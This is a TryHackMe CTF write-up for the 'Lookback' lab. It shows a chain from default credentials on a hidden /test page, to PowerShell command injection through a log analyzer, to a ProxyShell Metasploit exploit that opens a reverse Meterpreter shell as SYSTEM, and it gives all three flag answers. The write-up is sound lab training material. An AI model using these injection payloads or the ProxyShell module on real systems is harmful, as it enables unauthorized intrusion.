---
tags:
  - CTF
  - TryHackMe
  - writeup
  - windows
  - exchange
  - proxyshell
  - cve-2021-34473
  - command-injection
  - powershell
  - default-credentials
  - ssrf
  - metasploit
difficulty: Easy
platform: TryHackMe
date: 2026-04-03
status: Pwned ✅
flags:
  service: "THM{Security_Through_Obscurity_Is_Not_A_Defense}"
  user: "THM{Stop_Reading_Start_Doing}"
  root: "THM{Looking_Back_Is_Not_Always_Bad}"
---

# Lookback — TryHackMe

---

## Summary

Windows Server running Microsoft Exchange 2019 CU9 with IIS and RDP. A hidden `/test` endpoint protected by HTTP Basic Auth accepts default credentials (`admin:admin`), revealing the service flag and a log analyzer utility. The analyzer passes user input to PowerShell's `Get-Content`, enabling command injection to gain a shell as user `dev`. A TODO.txt on dev's desktop reveals an email address and notes that Exchange needs patching. Exchange version 15.02.0858.005 is vulnerable to ProxyShell (CVE-2021-34473), exploited via Metasploit for SYSTEM access and the root flag.

---

## Flags

| Question | Answer |
|----------|--------|
| Service user flag | `THM{Security_Through_Obscurity_Is_Not_A_Defense}` |
| User flag | `THM{Stop_Reading_Start_Doing}` |
| Root flag | `THM{Looking_Back_Is_Not_Always_Bad}` |

---

## Enumeration

```bash
echo "<TARGET_IP> WIN-12OUO7A66M7.thm.local thm.local" | sudo tee -a /etc/hosts
nmap -sC -sV <TARGET_IP>
```

```
80/tcp   open  http    Microsoft IIS httpd 10.0
443/tcp  open  https   Microsoft IIS httpd 10.0 (Exchange OWA)
3389/tcp open  rdp     Microsoft Terminal Services
```

### Web Recon

- **Port 80:** Blank page, but gobuster reveals `/test` and `/ecp`
- **Port 443:** Redirects to OWA (Outlook Web App) login page
- **SSL certificate SAN:** `WIN-12OUO7A66M7.thm.local`

```bash
gobuster dir -u http://<TARGET_IP>/ -w /usr/share/wordlists/dirb/common.txt -k
```

```
/test   (Status: 401 - Basic Auth required)
/ecp    (Status: 302 - Exchange Control Panel)
```

---

## Step 1 — Default Credentials on /test (Service Flag)

The `/test` endpoint requires HTTP Basic Authentication. Try default credentials:

- **Username:** `admin`
- **Password:** `admin`

Access is granted, revealing the first flag and a "Log Analyzer" web form with a file path input field.

**Service Flag:** `THM{Security_Through_Obscurity_Is_Not_A_Defense}`

> [!tip] **Always Try Default Credentials**
> Before brute-forcing, test common defaults: admin:admin, admin:password, guest:guest, administrator:administrator. Hidden admin panels with default creds are a consistent finding in real-world pentests.

---

## Step 2 — PowerShell Command Injection (User Flag)

### Understanding the Log Analyzer

The form takes a file path and displays its contents. Testing reveals the backend runs:

```powershell
Get-Content C:\<user_input>
```

### Escaping Get-Content

Inject a PowerShell command separator to break out of the `Get-Content` cmdlet:

```
Windows\win.ini; whoami
```

If `whoami` output appears, command injection is confirmed. The service runs as user `dev`.

### Reading the User Flag

```
Users\dev\Desktop\user.txt
```

Or via command injection:

```
Windows\win.ini; type C:\Users\dev\Desktop\user.txt
```

**User Flag:** `THM{Stop_Reading_Start_Doing}`

### Gathering Intel from TODO.txt

```
Windows\win.ini; type C:\Users\dev\Desktop\TODO.txt
```

The TODO file reveals:
- Exchange needs a security update
- Email address: `dev-infrastracture-team@thm.local` (note the typo)
- Additional contacts: `joe@thm.local`, `carol@thm.local`

> [!warning] **Email Typo in TODO.txt**
> The email address has a typo ("infrastracture" instead of "infrastructure"). Use it exactly as written when configuring the Metasploit exploit, or the exploit will fail.

---

## Step 3 — Exchange ProxyShell RCE (Root Flag)

### Version Identification

Via the command injection shell:

```powershell
GCM exsetup | % { $_.FileVersionInfo }
# ProductVersion: 15.02.0858.005
```

Exchange Server 2019 CU9 (March 2021) is vulnerable to **ProxyShell** (CVE-2021-34473, CVE-2021-34523, CVE-2021-31207).

### Metasploit Exploitation

```bash
msfconsole
msf6> use exploit/windows/http/exchange_proxyshell_rce
msf6> set RHOSTS WIN-12OUO7A66M7.thm.local
msf6> set EMAIL dev-infrastracture-team@thm.local
msf6> set LHOST <ATTACKER_IP>
msf6> set LPORT 4445
msf6> run
```

```
[+] The target is vulnerable.
[*] Meterpreter session 1 opened
meterpreter> getuid
Server username: NT AUTHORITY\SYSTEM
```

### Root Flag

```
meterpreter> cat C:\Users\Administrator\Documents\flag.txt
```

**Root Flag:** `THM{Looking_Back_Is_Not_Always_Bad}`

---

## Attack Chain Summary

```
Port 80 gobuster → /test endpoint (401 Basic Auth)
  → Default creds admin:admin → service flag
  → Log analyzer → PowerShell Get-Content injection
  → Command injection as dev → user flag + TODO.txt
  → TODO.txt reveals email + Exchange needs patching
  → Exchange 15.02.0858.005 → ProxyShell (CVE-2021-34473)
  → Metasploit exchange_proxyshell_rce → SYSTEM
  → Administrator\Documents → root flag
```

---

## Key Concepts

**Microsoft Exchange ProxyShell (CVE-2021-34473)**

ProxyShell is a chain of three vulnerabilities in Microsoft Exchange Server discovered by Orange Tsai: an SSRF (CVE-2021-34473) that bypasses ACLs by forging internal requests, a privilege escalation (CVE-2021-34523) that allows arbitrary PowerShell execution, and an arbitrary file write (CVE-2021-31207) via mailbox export. Together they allow unauthenticated RCE as SYSTEM. ProxyShell was actively exploited in the wild from August 2021 and remains one of the most impactful Exchange vulnerability chains. Exchange CU9 and earlier are affected.

**PowerShell Command Injection via Get-Content**

When a web application passes user input directly into a PowerShell cmdlet like `Get-Content C:\<input>`, the semicolon (`;`) character can terminate the current command and begin a new one. This is analogous to shell injection in Linux with `;`, `&&`, or `|`. Proper mitigation involves input validation (allowlisting path characters), parameterized commands, or using constrained language mode.

**Security Through Obscurity**

The first flag's value says it all. Hiding an admin panel at `/test` with default credentials is not security. The endpoint was trivially discoverable via directory enumeration. Real access controls require authentication with strong credentials, authorization checks, and network segmentation, not hidden URLs.

---

## Lessons Learned

1. **Directory enumeration finds hidden admin panels.** The `/test` endpoint was not linked from any page but was immediately discoverable with gobuster. Always enumerate directories on every port, even when an obvious application (Exchange) is present.

2. **Command injection in PowerShell uses semicolons.** When user input feeds into a PowerShell cmdlet, `;` terminates the current statement and allows arbitrary command execution. This is the Windows equivalent of Linux shell injection with `;` or `|`.

3. **Exchange version numbers map directly to CVEs.** Knowing the exact Exchange build number (via `exsetup.exe`) lets you immediately identify applicable vulnerabilities. The Microsoft Exchange build number reference page cross-references every CU to its CVE exposure.

4. **Preserve typos in exploit parameters.** The email address in TODO.txt contains a deliberate typo. Using the "correct" spelling instead of the typo will cause the exploit to fail because the mailbox doesn't exist under the corrected name.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `gobuster` | Directory enumeration (found /test, /ecp) |
| Browser | Default credential testing, command injection via log analyzer |
| Metasploit (`exchange_proxyshell_rce`) | ProxyShell exploitation for SYSTEM access |
| Wappalyzer (optional) | Exchange version fingerprinting |

---

*TryHackMe — Lookback | Pwned*
